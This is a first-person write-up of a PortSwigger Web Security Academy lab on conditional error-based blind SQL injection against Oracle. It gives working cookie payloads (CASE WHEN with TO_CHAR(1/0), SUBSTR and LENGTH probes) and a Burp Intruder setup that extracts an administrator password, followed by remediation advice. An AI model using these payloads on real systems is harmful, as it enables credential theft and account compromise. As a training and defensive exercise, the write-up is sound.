# Lab 12: Blind SQL Injection with Conditional Errors

## Lab Information

| Field | Details |
|---|---|
| Platform | PortSwigger Web Security Academy |
| Vulnerability | Blind SQL Injection |
| Difficulty | Practitioner |
| Attack Technique | Conditional Error-Based SQL Injection |
| Database | Oracle |
| Tool | Burp Suite Community Edition |
| Testing Tools | Burp Repeater and Intruder |
| Injection Point | `TrackingId` Cookie |
| Target Table | `users` |
| Target Account | `administrator` |
| Password Length | 20 characters |
| Lab Status | Solved |
| Lab URL | [Blind SQL injection with conditional errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors) |

---

## 1. Objective

The objective was to exploit a blind SQL injection vulnerability in the `TrackingId` cookie to retrieve the administrator's password.

Unlike the previous conditional-response lab, this exercise required using database errors as an information channel.

The goal was to:

1. Confirm the SQL injection vulnerability.
2. Identify the database syntax.
3. Establish a conditional error mechanism.
4. Confirm the administrator account exists.
5. Determine the administrator's password length.
6. Extract the password character by character.
7. Authenticate as the administrator and solve the lab.

## 2. Vulnerability Concept

Conditional error-based SQL injection is a form of blind SQL injection.

It allows an attacker to retrieve information by deliberately triggering database errors when a particular condition evaluates to TRUE.

In this lab, the injected SQL expression used division by zero:

```sql
TO_CHAR(1/0)
```

When the condition was TRUE, the database attempted the invalid division and generated an error.

When the condition was FALSE, the harmless alternative expression was executed.

The application's HTTP response provided the information channel:

| HTTP Response | Interpretation |
|---|---|
| 500 Internal Server Error | The condition evaluated to TRUE and triggered the database error |
| 200 OK | The condition evaluated to FALSE and no deliberate error was triggered |

This allowed sensitive information to be extracted without direct access to database query results.

## 3. Initial Observation

The vulnerable input was the `TrackingId` cookie.

I intercepted the application request using Burp Suite and modified the cookie value in Repeater.

### Initial test

```http
GET /filter?category=Lifestyle HTTP/2
Cookie: TrackingId=YOUR_TRACKING_ID';
```

**Response:**

```http
HTTP/2 500 Internal Server Error
```

Adding another single quote:

```http
GET /filter?category=Lifestyle HTTP/2
Cookie: TrackingId=YOUR_TRACKING_ID'';
```

**Response:**

```http
HTTP/2 200 OK
```

These tests indicated that the input was being interpreted in a SQL context and that quote balancing affected the query execution.

## 4. Methodology and Testing

### Step 1: Identify Oracle SQL Syntax

I tested an Oracle-specific query using the `dual` table.

**Payload:**

```sql
' || (SELECT '' FROM dual) || '
```

**HTTP Response:**

```http
HTTP/2 200 OK
```

**Observation:**

The query executed successfully.

The `dual` table is a special Oracle table commonly used when evaluating expressions that do not require retrieving data from an application table.

This provided evidence that Oracle-compatible SQL syntax was being used.

### Step 2: Establish Conditional Error Behaviour

Next, I tested whether a database error could be triggered conditionally.

**Payload:**

```sql
' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual) || '
```

**HTTP Response:**

```http
HTTP/2 500 Internal Server Error
```

**Explanation:**

The expression:

```sql
CASE WHEN (1=1)
```

evaluates to TRUE.

Therefore, Oracle executes:

```sql
TO_CHAR(1/0)
```

Division by zero generates a database error.

The `ELSE ''` expression provides a harmless alternative when the condition is FALSE.

This established the conditional error mechanism.

### Step 3: Confirm Access to the Users Table

Before extracting the password, I tested whether the `users` table could be queried.

**Payload:**

```sql
' || (SELECT '' FROM users WHERE ROWNUM = 1) || '
```

**HTTP Response:**

```http
HTTP/2 200 OK
```

**Observation:**

The query executed successfully.

The use of:

```sql
ROWNUM = 1
```

limits the result to one row in Oracle.

This confirmed that the table could be queried.

### Step 4: Confirm the Administrator Account Exists

I then constructed a conditional error query targeting the administrator account.

**Payload:**

```sql
' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
```

**HTTP Response:**

```http
HTTP/2 500 Internal Server Error
```

**Observation:**

The database generated an error, indicating that the administrator record was present and the TRUE condition was evaluated.

This established that the target account could be queried.

### Step 5: Determine the Administrator Password Length

Next, I tested whether the administrator's password contained 20 characters.

**Payload:**

```sql
' || (SELECT CASE WHEN LENGTH(password)=20 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
```

**HTTP Response:**

```http
HTTP/2 500 Internal Server Error
```

**Observation:**

The conditional error was triggered.

Therefore:

```sql
LENGTH(password)=20
```

evaluated to TRUE.

**Conclusion:** The administrator's password contained 20 characters.

### Step 6: Test Individual Password Characters

After determining the password length, I started extracting individual characters.

The first character test used:

**Payload:**

```sql
' || (SELECT CASE WHEN SUBSTR(password, 1, 1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
```

**HTTP Response:**

```http
HTTP/2 200 OK
```

**Observation:**

The condition was FALSE, meaning the first password character was not `a`.

The same process was then used to test other candidate characters.

The SQL function:

```sql
SUBSTR(password, 1, 1)
```

extracts one character from the password, starting at position 1.

The position was changed to retrieve subsequent characters.

## 5. Automating Password Extraction with Burp Intruder

Manually testing every possible character would be time-consuming.

I used Burp Intruder to automate the extraction process.

### Intruder Configuration

| Setting | Configuration |
|---|---|
| Tool | Burp Intruder |
| Attack Type | Sniper |
| Payload Position | Candidate character |
| Payload Marker | `$a$` |
| Payload Type | Simple list |
| Character Set | `a-z` and `0-9` |
| Number of Candidates | 36 |
| Password Length | 20 characters |

### Payload Template

```sql
' || (SELECT CASE WHEN SUBSTR(password,1,1)='$a$' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') || '
```

I highlighted the candidate character and configured Burp Intruder to replace it with the payload list.

### Character Extraction Process

The extraction process involved:

1. Selecting the password position.
2. Configuring the 36 possible characters.
3. Starting the Intruder attack.
4. Reviewing the HTTP responses.
5. Identifying the candidate that generated HTTP 500.
6. Recording the correct character.
7. Changing the password position.
8. Repeating until all 20 characters were recovered.

The HTTP response acted as the indicator:

- HTTP 500: Correct character.
- HTTP 200: Incorrect character.

After recovering the administrator's password, I proceeded to authenticate using the extracted credentials.

## 6. Administrator Authentication and Verification

I navigated to the application's login page and authenticated using the recovered administrator credentials.

The browser displayed:

```text
Congratulations, you solved the lab!
```

**Final Status: SOLVED**

## 7. Evidence Collected

| Test | Result |
|---|---|
| Unbalanced quote test | HTTP 500 |
| Balanced quote test | HTTP 200 |
| Oracle `dual` test | HTTP 200 |
| Conditional division-by-zero test | HTTP 500 |
| Query against `users` | HTTP 200 |
| Administrator account test | HTTP 500 |
| Password length test | HTTP 500 |
| First character candidate `a` | HTTP 200 |
| Character-by-character extraction | Completed |
| Administrator authentication | Successful |
| Lab verification | Solved |

Sensitive credentials and session information have been excluded from this report.

## 8. Lessons Learned

### A. Conditional Errors Can Reveal Database Information

An attacker can deliberately trigger database errors when specific conditions are TRUE.

### B. Oracle-Specific SQL Syntax

This lab introduced Oracle-specific features:

- `DUAL` — special Oracle table.
- `ROWNUM` — limits returned rows.
- `TO_CHAR()` — converts values to character data.
- `SUBSTR()` — extracts a substring.
- `CASE WHEN` — evaluates conditional expressions.

### C. Division by Zero as an Error Indicator

The expression:

```sql
TO_CHAR(1/0)
```

was used to deliberately trigger a database error.

### D. Password Length Identification

The `LENGTH()` function allowed the password length to be determined before character extraction.

### E. Character-by-Character Extraction

The `SUBSTR()` function allowed individual password characters to be tested.

### F. Burp Intruder Automation

Intruder reduced repetitive manual testing by automatically testing candidate characters and identifying responses that triggered database errors.

### G. Blind SQL Injection Can Compromise Accounts

Even without direct database output, conditional errors can reveal sensitive information and potentially lead to administrator account compromise.

## 9. Security Impact

In a real application, this vulnerability could allow an attacker to:

- Extract sensitive information from database tables.
- Determine password lengths and recover password values.
- Compromise privileged accounts.
- Access confidential user information.
- Gain unauthorised access to application functionality.

The absence of direct database output does not eliminate the security impact of SQL injection.

## 10. Recommended Remediation

### A. Use Parameterised Queries

Use prepared statements and parameterised queries to prevent user-controlled input from being interpreted as SQL code.

### B. Treat Cookies as Untrusted Input

Cookie values must be validated and safely handled before they are used in database queries.

### C. Apply Least-Privilege Database Permissions

The application's database account should only have access to the data and operations required by the application.

### D. Implement Secure Error Handling

Avoid exposing database errors or allowing differences in error behaviour to reveal sensitive information.

### E. Protect Password Storage

Passwords should be stored using secure password-hashing algorithms with unique salts.

### F. Conduct Security Testing

Regularly test application inputs, including cookies, headers, query parameters, and request bodies, for SQL injection vulnerabilities.

## 11. References

- [PortSwigger — SQL Injection](https://portswigger.net/web-security/sql-injection)
- [PortSwigger — Blind SQL Injection](https://portswigger.net/web-security/sql-injection/blind)
- [PortSwigger — Blind SQL Injection with Conditional Errors](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-errors)
- [PortSwigger — Burp Intruder](https://portswigger.net/burp/documentation/desktop/tools/intruder)

---

## 12. Final Takeaway

This lab demonstrated how conditional database errors can be used as an information channel to extract sensitive data.

By combining Oracle SQL functions, conditional expressions, division-by-zero errors, and Burp Intruder automation, I successfully extracted the administrator's password and authenticated as the administrator.

**Primary Technique:** Conditional Error-Based Blind SQL Injection.

**Database:** Oracle.

**Injection Point:** `TrackingId` Cookie.

**Automation Tool:** Burp Intruder.

**Lab Result:** Successfully completed.
